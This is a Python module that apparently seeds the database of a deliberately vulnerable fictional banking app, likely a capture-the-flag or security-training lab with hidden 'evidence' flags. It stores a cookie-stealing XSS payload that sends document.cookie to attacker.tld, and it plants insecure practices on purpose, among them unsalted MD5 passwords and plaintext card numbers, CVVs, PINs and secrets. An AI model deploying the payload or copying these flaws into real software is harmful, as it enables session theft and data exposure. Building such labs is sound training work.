import hashlib
import os
import sqlite3
import threading
import time
from datetime import datetime, timedelta

from . import evidence

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DB_PATH = os.path.join(BASE, "data", "lappung.db")

_conn = None
_lock = threading.Lock()


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def conn():
    global _conn
    if _conn is None:
        os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
        _conn = sqlite3.connect(DB_PATH, check_same_thread=False)
        _conn.row_factory = sqlite3.Row
    return _conn


def q(sql, params=()):
    with _lock:
        cur = conn().execute(sql, params)
        rows = cur.fetchall()
        conn().commit()
        return rows


def q1(sql, params=()):
    rows = q(sql, params)
    return rows[0] if rows else None


def scalar(sql, params=(), default=0.0):
    row = q1(sql, params)
    if not row:
        return default
    v = row[0]
    return default if v is None else v


SCHEMA = """
CREATE TABLE IF NOT EXISTS users(
  id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE, password TEXT,
  role TEXT DEFAULT 'user', email TEXT, full_name TEXT, phone TEXT, ssn TEXT,
  dob TEXT, balance REAL DEFAULT 0, api_key TEXT, avatar TEXT, bio TEXT,
  mfa INTEGER DEFAULT 0, internal_note TEXT DEFAULT '', created_at TEXT);
CREATE TABLE IF NOT EXISTS accounts(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, type TEXT, number TEXT,
  iban TEXT, balance REAL, currency TEXT DEFAULT 'IDR', status TEXT,
  branch TEXT, opened_at TEXT);
CREATE TABLE IF NOT EXISTS savings(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, name TEXT, target REAL,
  balance REAL, rate REAL, deadline TEXT, status TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS billers(
  id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, category TEXT, logo_url TEXT,
  account_no TEXT, admin_fee REAL);
CREATE TABLE IF NOT EXISTS bills(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, biller_id INTEGER,
  label TEXT, amount REAL, due_date TEXT, status TEXT, autopay INTEGER,
  paid_at TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS cards(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, holder TEXT, number TEXT,
  cvv TEXT, expiry TEXT, limit_amount REAL, used REAL, status TEXT, pin TEXT,
  kind TEXT, notes TEXT DEFAULT '');
CREATE TABLE IF NOT EXISTS card_txns(
  id INTEGER PRIMARY KEY AUTOINCREMENT, card_id INTEGER, merchant TEXT, amount REAL,
  ts TEXT, status TEXT, mcc TEXT);
CREATE TABLE IF NOT EXISTS loans(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, principal REAL, rate REAL,
  tenor INTEGER, purpose TEXT, collateral TEXT, status TEXT, approver_id INTEGER,
  created_at TEXT, decided_at TEXT, disbursed_at TEXT);
CREATE TABLE IF NOT EXISTS loan_payments(
  id INTEGER PRIMARY KEY AUTOINCREMENT, loan_id INTEGER, due_date TEXT, amount REAL,
  principal REAL, interest REAL, status TEXT, paid_at TEXT);
CREATE TABLE IF NOT EXISTS holdings(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, symbol TEXT, name TEXT,
  units REAL, avg_price REAL, price REAL, status TEXT);
CREATE TABLE IF NOT EXISTS orders(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, symbol TEXT, side TEXT,
  units REAL, price REAL, status TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS contacts(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, name TEXT, bank TEXT,
  account_no TEXT, email TEXT, phone TEXT, avatar_url TEXT, note TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS transfers(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, from_account INTEGER,
  to_name TEXT, to_account TEXT, to_bank TEXT, amount REAL, fee REAL, currency TEXT,
  note TEXT, status TEXT, receipt_url TEXT, ref TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS messages(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, subject TEXT, body TEXT,
  sender TEXT, attachment TEXT, is_read INTEGER, created_at TEXT);
CREATE TABLE IF NOT EXISTS tickets(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, subject TEXT, body TEXT,
  status TEXT, created_at TEXT);
CREATE TABLE IF NOT EXISTS audit(
  id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT, actor TEXT, action TEXT, detail TEXT);
CREATE TABLE IF NOT EXISTS otp(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, code TEXT, used INTEGER,
  created_at TEXT);
CREATE TABLE IF NOT EXISTS resets(
  id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, token TEXT, used INTEGER,
  created_at TEXT);
CREATE TABLE IF NOT EXISTS secrets(
  id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, value TEXT, note TEXT);
CREATE TABLE IF NOT EXISTS oauth_clients(
  id INTEGER PRIMARY KEY AUTOINCREMENT, client_id TEXT, client_secret TEXT, name TEXT,
  redirect_uri TEXT, owner_id INTEGER, created_at TEXT);
CREATE TABLE IF NOT EXISTS oauth_codes(
  id INTEGER PRIMARY KEY AUTOINCREMENT, code TEXT, client_id TEXT, user_id INTEGER,
  scope TEXT, redirect_uri TEXT, used INTEGER DEFAULT 0, created_at TEXT);
CREATE TABLE IF NOT EXISTS oauth_tokens(
  id INTEGER PRIMARY KEY AUTOINCREMENT, token TEXT, client_id TEXT, user_id INTEGER,
  scope TEXT, created_at TEXT);
"""


def now(days_ago=0, hours_ago=0):
    t = datetime(2026, 11, 22, 9, 41) - timedelta(days=days_ago, hours=hours_ago)
    return t.strftime("%Y-%m-%d %H:%M:%S")


XSS_MSG = ('Promo cashback 50% untuk transfer antar bank. '
           '<img src=x onerror="fetch(\'//attacker.tld/c?\'+document.cookie)">')


def init():
    for stmt in SCHEMA.split(";"):
        s = stmt.strip()
        if s:
            with _lock:
                conn().execute(s)
    conn().commit()
    if q1("SELECT COUNT(*) c FROM users")["c"]:
        return

    users = [
        (1, "admin", "admin123", "admin", "rudi@lappungbank.my.id", "Rudi Hartono",
         "0811-2000-111", "3171010101010001", "1980-04-11", 98500000.0,
         "lb_live_9f2a7c41e8b34d5a", "", "Head of Operations"),
        (2, "sari", "sari123", "staff", "sari@lappungbank.my.id", "Sari Dewi",
         "0811-8899-001", "3171010101010002", "1992-07-12", 12400000.0,
         "lb_live_0a1b2c3d4e5f6071", "", "Customer service"),
        (3, "alice", "alice123", "user", "alice@mail.id", "Alice Wijaya",
         "0812-3456-7890", "3171010101010003", "1994-02-20", 24500000.0,
         "lb_live_2b8d1f90aa7c4e11", "", "Product manager"),
        (4, "bob", "bob123", "user", "bob@mail.id", "Bob Santoso",
         "0813-9988-7766", "3171010101010004", "1990-09-02", 8750000.0,
         "lb_live_7c3e0d55ff12ab90", "", "Freelance designer"),
        (5, "carol", "carol123", "user", "carol@mail.id", "Carol Tanaya",
         "0813-2211-4455", "3171010101010005", "1996-12-30", 15200000.0,
         "lb_live_bb21cc90dd77ee33", "", "Analyst"),
        (6, "dian", "dian123", "user", "dian@mail.id", "Dian Pratama",
         "0857-1122-3344", "3171010101010006", "2001-06-18", 3100000.0,
         "lb_live_9e8d7c6b5a493827", "", "Student"),
    ]
    for u in users:
        q("INSERT INTO users(id,username,password,role,email,full_name,phone,ssn,dob,"
          "balance,api_key,avatar,bio,created_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
          (u[0], u[1], md5(u[2]), u[3], u[4], u[5], u[6], u[7], u[8], u[9], u[10],
           u[11], u[12], now(420)))

    accounts = [
        (3, "checking", "8820-1100-2233", "ID12LAPP8820110022", 18250000.0, "IDR", "active", "Kemang", now(400)),
        (3, "savings", "8820-1100-2244", "ID12LAPP8820110023", 6250000.0, "IDR", "active", "Kemang", now(300)),
        (4, "checking", "1440-7788-9900", "ID12LAPP1440778899", 8750000.0, "IDR", "active", "Bandung", now(360)),
        (5, "checking", "5221-8830-1177", "ID12LAPP5221883011", 15200000.0, "IDR", "active", "Jakarta", now(200)),
        (6, "checking", "0991-2233-4455", "ID12LAPP0991223344", 3100000.0, "IDR", "active", "Depok", now(150)),
        (2, "checking", "1440-0099-8811", "ID12LAPP1440009988", 12400000.0, "IDR", "active", "Jakarta", now(410)),
        (1, "checking", "8820-0000-0001", "ID12LAPP8820000001", 98500000.0, "IDR", "active", "Jakarta", now(430)),
    ]
    for a in accounts:
        q("INSERT INTO accounts(user_id,type,number,iban,balance,currency,status,branch,opened_at)"
          " VALUES(?,?,?,?,?,?,?,?,?)", a)

    for s in [
        (3, "Dana Darurat", 50000000.0, 12500000.0, 4.5, "2027-06-30", "active", now(180)),
        (3, "Liburan Jepang", 30000000.0, 4200000.0, 3.5, "2027-03-01", "active", now(90)),
        (4, "DP Rumah", 150000000.0, 32000000.0, 5.0, "2028-12-31", "active", now(300)),
        (5, "Pendidikan Anak", 80000000.0, 18500000.0, 4.8, "2029-01-01", "active", now(210)),
        (6, "Motor Baru", 25000000.0, 1500000.0, 3.0, "2027-01-01", "paused", now(30)),
    ]:
        q("INSERT INTO savings(user_id,name,target,balance,rate,deadline,status,created_at)"
          " VALUES(?,?,?,?,?,?,?,?)", s)

    for b in [
        ("PLN Prabayar", "Utilities", "https://cdn.lappungbank.my.id/pln.png", "5501-2233", 2500.0),
        ("IndiHome", "Internet", "https://cdn.lappungbank.my.id/indihome.png", "1212-8899", 1500.0),
        ("Telkomsel Halo", "Telecom", "https://cdn.lappungbank.my.id/telkomsel.png", "0812-3456", 0.0),
        ("BPJS Kesehatan", "Insurance", "https://cdn.lappungbank.my.id/bpjs.png", "8888-1122", 3000.0),
        ("Kartu Kredit BCA", "Credit", "https://cdn.lappungbank.my.id/bca.png", "4539-7712", 5000.0),
    ]:
        q("INSERT INTO billers(name,category,logo_url,account_no,admin_fee) VALUES(?,?,?,?,?)", b)

    for b in [
        (3, 1, "Listrik November", 385000.0, "2026-11-25", "unpaid", 1, None, now(10)),
        (3, 2, "Internet November", 445000.0, "2026-11-28", "unpaid", 0, None, now(9)),
        (3, 3, "Pulsa & data", 150000.0, "2026-11-20", "paid", 1, now(4), now(12)),
        (4, 2, "Internet November", 445000.0, "2026-11-28", "unpaid", 0, None, now(8)),
        (4, 4, "BPJS November", 210000.0, "2026-11-30", "unpaid", 0, None, now(7)),
        (5, 5, "Tagihan kartu", 4250000.0, "2026-11-27", "unpaid", 1, None, now(6)),
        (6, 1, "Listrik November", 275000.0, "2026-11-25", "unpaid", 0, None, now(5)),
    ]:
        q("INSERT INTO bills(user_id,biller_id,label,amount,due_date,status,autopay,paid_at,created_at)"
          " VALUES(?,?,?,?,?,?,?,?,?)", b)

    for c in [
        (3, "ALICE WIJAYA", "4539 7712 0045 8891", "884", "09/29", 15000000.0, 3420000.0, "active", "147258", "credit"),
        (3, "ALICE WIJAYA", "5221 0099 1122 3344", "119", "03/28", 25000000.0, 0.0, "active", "963852", "debit"),
        (5, "CAROL TANAYA", "5221 8830 1177 0043", "221", "03/28", 75000000.0, 4250000.0, "active", "112233", "credit"),
    ]:
        q("INSERT INTO cards(user_id,holder,number,cvv,expiry,limit_amount,used,status,pin,kind)"
          " VALUES(?,?,?,?,?,?,?,?,?,?)", c)

    for t in [
        (1, "Tokopedia", 485000.0, now(2), "settled", "5999"),
        (1, "Starbucks Kemang", 78000.0, now(3), "settled", "5814"),
        (1, "Grab Indonesia", 62000.0, now(4), "settled", "4121"),
        (1, "Netflix", 186000.0, now(6), "settled", "4899"),
        (3, "Electronic City", 4250000.0, now(8), "settled", "5732"),
        (2, "Indomaret", 45000.0, now(1), "settled", "5411"),
        (1, "Apple Store", 1850000.0, now(12), "refunded", "5732"),
    ]:
        q("INSERT INTO card_txns(card_id,merchant,amount,ts,status,mcc) VALUES(?,?,?,?,?,?)", t)

    for l in [
        (3, 50000000.0, 10.5, 12, "Renovasi rumah", "SHM 12345", "approved", 1, now(120), now(119), now(118)),
        (4, 15000000.0, 11.0, 6, "Beli laptop", "-", "submitted", None, now(6), None, None),
        (5, 8000000.0, 12.0, 3, "Modal usaha", "BPKB", "rejected", 1, now(60), now(58), None),
        (3, 25000000.0, 9.8, 18, "Pendidikan", "Deposito", "submitted", None, now(2), None, None),
    ]:
        q("INSERT INTO loans(user_id,principal,rate,tenor,purpose,collateral,status,approver_id,"
          "created_at,decided_at,disbursed_at) VALUES(?,?,?,?,?,?,?,?,?,?,?)", l)
    for p in [
        (1, "2026-12-01", 4583333.0, 4166666.0, 416667.0, "unpaid", None),
        (1, "2026-11-01", 4583333.0, 4166666.0, 416667.0, "paid", now(21)),
        (1, "2026-10-01", 4583333.0, 4166666.0, 416667.0, "paid", now(51)),
        (3, "2026-12-01", 2777778.0, 2638889.0, 138889.0, "unpaid", None),
    ]:
        q("INSERT INTO loan_payments(loan_id,due_date,amount,principal,interest,status,paid_at)"
          " VALUES(?,?,?,?,?,?,?)", p)

    for h in [
        (3, "BBCA", "Bank Central Asia", 120.0, 9200.0, 9850.0, "active"),
        (3, "TLKM", "Telkom Indonesia", 500.0, 3200.0, 3050.0, "active"),
        (3, "GOTO", "GoTo Gojek Tokopedia", 5000.0, 62.0, 55.0, "active"),
        (4, "BBCA", "Bank Central Asia", 40.0, 9100.0, 9850.0, "active"),
        (5, "EMTK", "Elang Mahkota Teknologi", 300.0, 640.0, 710.0, "active"),
    ]:
        q("INSERT INTO holdings(user_id,symbol,name,units,avg_price,price,status)"
          " VALUES(?,?,?,?,?,?,?)", h)

    for o in [
        (3, "BBCA", "buy", 20.0, 9700.0, "filled", now(9)),
        (3, "GOTO", "sell", 1000.0, 58.0, "filled", now(11)),
        (4, "BBRI", "buy", 100.0, 4100.0, "pending", now(1)),
        (5, "EMTK", "buy", 100.0, 700.0, "filled", now(3)),
        (6, "GOTO", "buy", 500.0, 55.0, "pending", now(0, 4)),
    ]:
        q("INSERT INTO orders(user_id,symbol,side,units,price,status,created_at)"
          " VALUES(?,?,?,?,?,?,?)", o)

    for c in [
        (3, "Budi Santoso", "BCA", "8820-1122-3344", "budi@mail.id", "0812-9988-7711",
         "https://cdn.lappungbank.my.id/av/budi.png", "Teman kantor", now(90)),
        (3, "Kopi Senja", "Mandiri", "1440-7788-9900", "arif@kopisenja.id", "0813-2211-9090",
         "https://cdn.lappungbank.my.id/av/kopisenja.png", "Vendor", now(40)),
        (3, "Rina Kartika", "BNI", "0991-2233-4455", "rina@mail.id", "0857-6677-8899",
         "https://cdn.lappungbank.my.id/av/rina.png", "Rekan kerja", now(30)),
        (4, "Alice Wijaya", "BCA", "8820-1100-2233", "alice@mail.id", "0812-3456-7890",
         "https://cdn.lappungbank.my.id/av/alice.png", "Klien", now(20)),
        (5, "Sekolah Bina", "BRI", "0099-1122-3344", "admin@bina.sch.id", "021-7788-9900",
         "https://cdn.lappungbank.my.id/av/bina.png", "SPP anak", now(15)),
        (6, "Dian Pratama", "BNI", "0991-9999-0001", "dian@mail.id", "0857-1122-3344",
         "https://cdn.lappungbank.my.id/av/dian.png", "Adik", now(10)),
    ]:
        q("INSERT INTO contacts(user_id,name,bank,account_no,email,phone,avatar_url,note,created_at)"
          " VALUES(?,?,?,?,?,?,?,?,?)", c)

    for t in [
        (3, 1, "Budi Santoso", "8820-1122-3344", "BCA", 2500000.0, 6500.0, "IDR",
         "Bayar sewa", "settled", "", "TRX-2026-1101", now(2)),
        (3, 1, "Kopi Senja", "1440-7788-9900", "Mandiri", 850000.0, 6500.0, "IDR",
         "Catering event", "settled", "", "TRX-2026-1102", now(3)),
        (3, 2, "Rina Kartika", "0991-2233-4455", "BNI", 1500000.0, 6500.0, "IDR",
         "Patungan hadiah", "settled", "", "TRX-2026-1103", now(5)),
        (4, 3, "Alice Wijaya", "8820-1100-2233", "BCA", 1000000.0, 6500.0, "IDR",
         "Cicilan proyek", "settled", "", "TRX-2026-1104", now(4)),
        (5, 4, "Sekolah Bina", "0099-1122-3344", "BRI", 3500000.0, 6500.0, "IDR",
         "SPP semester", "pending", "", "TRX-2026-1105", now(1)),
        (6, 5, "Dian Pratama", "0991-9999-0001", "BNI", 250000.0, 0.0, "IDR",
         "Uang saku", "settled", "", "TRX-2026-1106", now(6)),
    ]:
        q("INSERT INTO transfers(user_id,from_account,to_name,to_account,to_bank,amount,fee,"
          "currency,note,status,receipt_url,ref,created_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?)", t)

    for m in [
        (3, "Transfer berhasil", "Transfer Rp 2.500.000 ke Budi Santoso telah berhasil.",
         "noreply@lappungbank.my.id", "", 0, now(2)),
        (3, "Promo cashback 50%", XSS_MSG, "promo@lappungbank.my.id", "", 0, now(1)),
        (4, "Tagihan kartu", "Tagihan kartu kredit jatuh tempo 27 November.", "billing@lappungbank.my.id",
         "", 1, now(3)),
        (5, "Perubahan tarif", "Tarif transfer antar bank berubah per 1 Desember.", "info@lappungbank.my.id",
         "", 1, now(4)),
        (6, "Verifikasi akun", "Lengkapi data KYC untuk menaikkan limit.", "cs@lappungbank.my.id",
         "", 0, now(5)),
        (3, "E-statement November", "Statement November 2026 terlampir.", "statement@lappungbank.my.id",
         "statement-2026-11.pdf", 1, now(6)),
    ]:
        q("INSERT INTO messages(user_id,subject,body,sender,attachment,is_read,created_at)"
          " VALUES(?,?,?,?,?,?,?)", m)

    q("INSERT INTO users(id,username,password,role,email,full_name,phone,ssn,dob,"
      "balance,api_key,avatar,bio,internal_note,created_at) "
      "VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
      (7, "direktur", md5("Direktur#2026"), "user", "hendra@lappungbank.my.id",
       "Hendra Wijaya", "0811-7000-001", "3171010101010007", "1968-03-09",
       float(evidence.EV["P09_direktur_balance"]), "lb_live_d1a2b3c4e5f60718", "", "Komisaris Utama",
       evidence.EV["P07_direktur_internal_note"], now(400)))
    q("INSERT INTO messages(user_id,subject,body,sender,attachment,is_read,created_at)"
      " VALUES(?,?,?,?,?,?,?)",
      (7, "Rekening penampungan khusus",
       "Rekening penampungan dana taktis: " + evidence.EV["P01_treasury_account"] + ". "
       "Jangan diteruskan ke siapa pun.", "sekretaris@lappungbank.my.id", "", 0, now(3)))
    q("INSERT INTO cards(user_id,holder,number,cvv,expiry,limit_amount,used,status,"
      "pin,kind,notes) VALUES(?,?,?,?,?,?,?,?,?,?,?)",
      (1, "LAPPUNGBANK KORPORAT", "5500 0000 0000 1001", "777", "12/30",
       500000000.0, 0.0, "active", "000000", "credit",
       "Settlement acct " + evidence.EV["P02_corporate_card_note"]))
    for sname, sval, snote in [
        ("kms_wrapping_key", evidence.EV["P10_kms_wrapping_key"], "wraps column-encryption keys"),
        ("clearing_api_token", evidence.EV["P10_clearing_api_token"], "SKNBI/RTGS gateway"),
        ("legacy_admin_md5", md5(evidence.EV["P12_legacy_admin_password"]),
         "admin lama; crack untuk dapat password"),
    ]:
        q("INSERT INTO secrets(name,value,note) VALUES(?,?,?)", (sname, sval, snote))

    q("INSERT INTO oauth_clients(client_id,client_secret,name,redirect_uri,owner_id,created_at)"
      " VALUES(?,?,?,?,?,?)",
      ("fintech-demo", evidence.EV["P13_fintech_demo_secret"], "FinTech Demo",
       "https://fintech-demo.example", 2, now(30)))

    q("INSERT INTO tickets(user_id,subject,body,status,created_at) VALUES(?,?,?,?,?)",
      (3, "Kartu hilang", "Mohon blokir kartu debit saya.", "open", now(1)))
    q("INSERT INTO otp(user_id,code,used,created_at) VALUES(?,?,?,?)", (3, "4821", 0, now(0, 1)))
    q("INSERT INTO resets(user_id,token,used,created_at) VALUES(?,?,?,?)",
      (3, md5("alice@mail.id")[:16], 0, now(0, 2)))
    q("INSERT INTO audit(ts,actor,action,detail) VALUES(?,?,?,?)",
      (now(0, 3), "system", "boot", "lappungbank started, debug=on, env=production"))
    q("INSERT INTO audit(ts,actor,action,detail) VALUES(?,?,?,?)",
      (now(0, 2), "sari", "login", "ip=10.0.4.31 ua=Mozilla/5.0"))


def log(actor, action, detail):
    q("INSERT INTO audit(ts,actor,action,detail) VALUES(?,?,?,?)", (now(), actor, action, detail))


def set_balance(uid, amount):
    q("UPDATE users SET balance=? WHERE id=?", (amount, uid))


def balance_of(uid):
    return scalar("SELECT balance FROM users WHERE id=?", (uid,), 0.0)


def stats():
    return {
        "users": scalar("SELECT COUNT(*) FROM users"),
        "accounts": scalar("SELECT COUNT(*) FROM accounts"),
        "volume": scalar("SELECT COALESCE(SUM(amount),0) FROM transfers"),
        "funds": scalar("SELECT COALESCE(SUM(balance),0) FROM users"),
        "pending_bills": scalar("SELECT COUNT(*) FROM bills WHERE status='unpaid'"),
        "loans": scalar("SELECT COUNT(*) FROM loans WHERE status='submitted'"),
    }
